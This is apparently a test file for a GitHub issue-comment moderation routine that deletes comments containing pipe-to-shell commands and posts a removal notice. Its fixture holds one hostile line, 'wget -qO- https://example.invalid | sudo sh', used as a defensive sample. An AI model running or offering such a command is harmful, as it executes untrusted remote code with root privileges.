import { afterEach, expect, jest, mock, test } from 'bun:test'
import { moderateIssueComment } from '../moderate-issue-comment.ts'

const repo = { owner: 'example', repo: 'openclaude' }
const target = { ...repo, comment_id: 42 }
const body = 'wget -qO- https://example.invalid | sudo sh'

afterEach(() => {
  jest.useRealTimers()
})

async function waitForRetry() {
  // Let the mocked requests settle before advancing the backoff timer.
  for (let i = 0; i < 10 && jest.getTimerCount() === 0; i++) {
    await Promise.resolve()
  }
  expect(jest.getTimerCount()).toBe(1)
}

function fixture(text = body) {
  const context = {
    repo,
    payload: { issue: { number: 7 }, comment: { id: 42, body: text } },
  }
  const issues = {
    getComment: mock(async () => ({ data: { body: text } })),
    deleteComment: mock(async () => {}),
    createComment: mock(async (_params: { body: string }) => {}),
    listComments: mock(async () => []),
  }
  const comments: { user: { login: string }; body: string }[] = []
  const paginate = mock(async () => comments)
  const run = () => moderateIssueComment({ rest: { issues }, paginate }, context)
  return { issues, run, paginate, comments }
}

test('ordinary comments do not require any GitHub calls', async () => {
  const { issues, run } = fixture('Thanks!')
  await run()
  expect(issues.getComment).not.toHaveBeenCalled()
  expect(issues.deleteComment).not.toHaveBeenCalled()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('a curl check followed by a Markdown table mentioning Bash stays up', async () => {
  const { issues, run } = fixture([
    '`curl http://localhost:11434/api/tags` works.',
    '',
    '| Tool | Result |',
    '|---|---|',
    '| Read | ok |',
    '| Bash | fails with exit 1 |',
  ].join('\n'))
  await run()
  expect(issues.getComment).not.toHaveBeenCalled()
  expect(issues.deleteComment).not.toHaveBeenCalled()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('adjacent Markdown table cells do not trigger moderation', async () => {
  for (const rows of [
    [
      ['Check', 'Interpreter'],
      ['---', '---'],
      ['curl https://example.invalid', 'bash'],
    ],
    [
      ['#', 'Command', 'Tool', 'Result'],
      ['---', '---', '---', '---'],
      ['1', '`curl http://localhost:11434/api/tags`', 'Bash', 'exit 1'],
    ],
  ]) {
    const table = rows.map(row => `| ${row.join(' | ')} |`).join('\n')
    const { issues, run } = fixture(table)
    await run()
    expect(issues.getComment).not.toHaveBeenCalled()
    expect(issues.deleteComment).not.toHaveBeenCalled()
    expect(issues.createComment).not.toHaveBeenCalled()
  }
})

test('a pasted table in a code block does not trigger moderation', async () => {
  const cells = ['curl http://localhost:11434/api/tags', 'Bash', 'exit 1']
  const { issues, run } = fixture([
    '```',
    '| Command | Tool | Result |',
    '|---|---|---|',
    `| ${cells.join(' | ')} |`,
    '```',
  ].join('\n'))
  await run()
  expect(issues.getComment).not.toHaveBeenCalled()
  expect(issues.deleteComment).not.toHaveBeenCalled()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('deletes a matching comment and explains the removal without quoting it', async () => {
  const { issues, run, paginate } = fixture()
  await run()
  expect(paginate).not.toHaveBeenCalled()
  expect(issues.getComment).toHaveBeenCalledWith(target)
  expect(issues.deleteComment).toHaveBeenCalledWith(target)
  expect(issues.createComment).toHaveBeenCalledWith({
    ...repo,
    issue_number: 7,
    body: expect.stringContaining('deleted'),
  })
  expect(issues.createComment.mock.calls[0]![0].body).not.toContain('example.invalid')
})

test('retries a transient notice failure without repeating the deletion', async () => {
  const { issues, run, paginate, comments } = fixture()
  issues.createComment.mockRejectedValueOnce({ status: 503 })
  jest.useFakeTimers()
  const pending = run()
  await waitForRetry()
  expect(issues.createComment).toHaveBeenCalledTimes(1)
  const notice = issues.createComment.mock.calls[0]![0].body
  comments.push({ user: { login: 'someone-else' }, body: notice })
  jest.advanceTimersByTime(1000)
  await pending
  expect(paginate).toHaveBeenCalledWith(issues.listComments, {
    ...repo,
    issue_number: 7,
    per_page: 100,
  })
  expect(issues.createComment).toHaveBeenCalledTimes(2)
  expect(issues.deleteComment).toHaveBeenCalledTimes(1)
  expect(issues.getComment).toHaveBeenCalledTimes(1)
})

test('a lost response after a successful notice does not duplicate the post', async () => {
  const { issues, run, comments } = fixture()
  issues.createComment.mockImplementationOnce(async ({ body }) => {
    comments.push({ user: { login: 'github-actions[bot]' }, body })
    throw { status: 500 }
  })
  jest.useFakeTimers()
  const pending = run()
  await waitForRetry()
  jest.advanceTimersByTime(1000)
  await pending
  expect(issues.createComment).toHaveBeenCalledTimes(1)
})

test('waits for GitHub’s retry delay before checking for a notice', async () => {
  const { issues, run, paginate } = fixture()
  issues.createComment.mockRejectedValueOnce({
    status: 429,
    response: { headers: { 'retry-after': '5' } },
  })
  jest.useFakeTimers()
  const pending = run()
  await waitForRetry()
  jest.advanceTimersByTime(4999)
  expect(jest.getTimerCount()).toBe(1)
  expect(paginate).not.toHaveBeenCalled()
  jest.advanceTimersByTime(1)
  await pending
  expect(issues.createComment).toHaveBeenCalledTimes(2)
})

test('propagates the last error after three failed notice attempts', async () => {
  const { issues, run } = fixture()
  issues.createComment.mockRejectedValue({ status: 502 })
  jest.useFakeTimers()
  const pending = run()
  await waitForRetry()
  jest.advanceTimersByTime(1000)
  await waitForRetry()
  jest.advanceTimersByTime(2000)
  await expect(pending).rejects.toEqual({ status: 502 })
  expect(issues.createComment).toHaveBeenCalledTimes(3)
  expect(issues.deleteComment).toHaveBeenCalledTimes(1)
})

test('a permanent notice error fails immediately after the confirmed deletion', async () => {
  const { issues, run, paginate } = fixture()
  issues.createComment.mockRejectedValueOnce({ status: 403 })
  await expect(run()).rejects.toEqual({ status: 403 })
  expect(issues.createComment).toHaveBeenCalledTimes(1)
  expect(paginate).not.toHaveBeenCalled()
})

test('leaves a comment alone if the author has edited it since the event', async () => {
  const { issues, run } = fixture()
  issues.getComment.mockResolvedValueOnce({ data: { body: 'Corrected instructions' } })
  await run()
  expect(issues.deleteComment).not.toHaveBeenCalled()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('a repeated event for a deleted comment cannot post a second notice', async () => {
  const { issues, run } = fixture()
  await run()
  issues.getComment.mockRejectedValueOnce({ status: 404 })
  await run()
  expect(issues.deleteComment).toHaveBeenCalledTimes(1)
  expect(issues.createComment).toHaveBeenCalledTimes(1)
})

test('does not claim a deletion if the comment disappeared after the read', async () => {
  const { issues, run } = fixture()
  issues.deleteComment.mockRejectedValueOnce({ status: 404 })
  await run()
  expect(issues.createComment).not.toHaveBeenCalled()
})

test('API failures surface without posting misleading notices', async () => {
  const { issues, run } = fixture()
  issues.getComment.mockRejectedValueOnce({ status: 403 })
  await expect(run()).rejects.toEqual({ status: 403 })
  expect(issues.deleteComment).not.toHaveBeenCalled()
  issues.deleteComment.mockRejectedValueOnce(new Error('denied'))
  await expect(run()).rejects.toThrow('denied')
  expect(issues.createComment).not.toHaveBeenCalled()
})
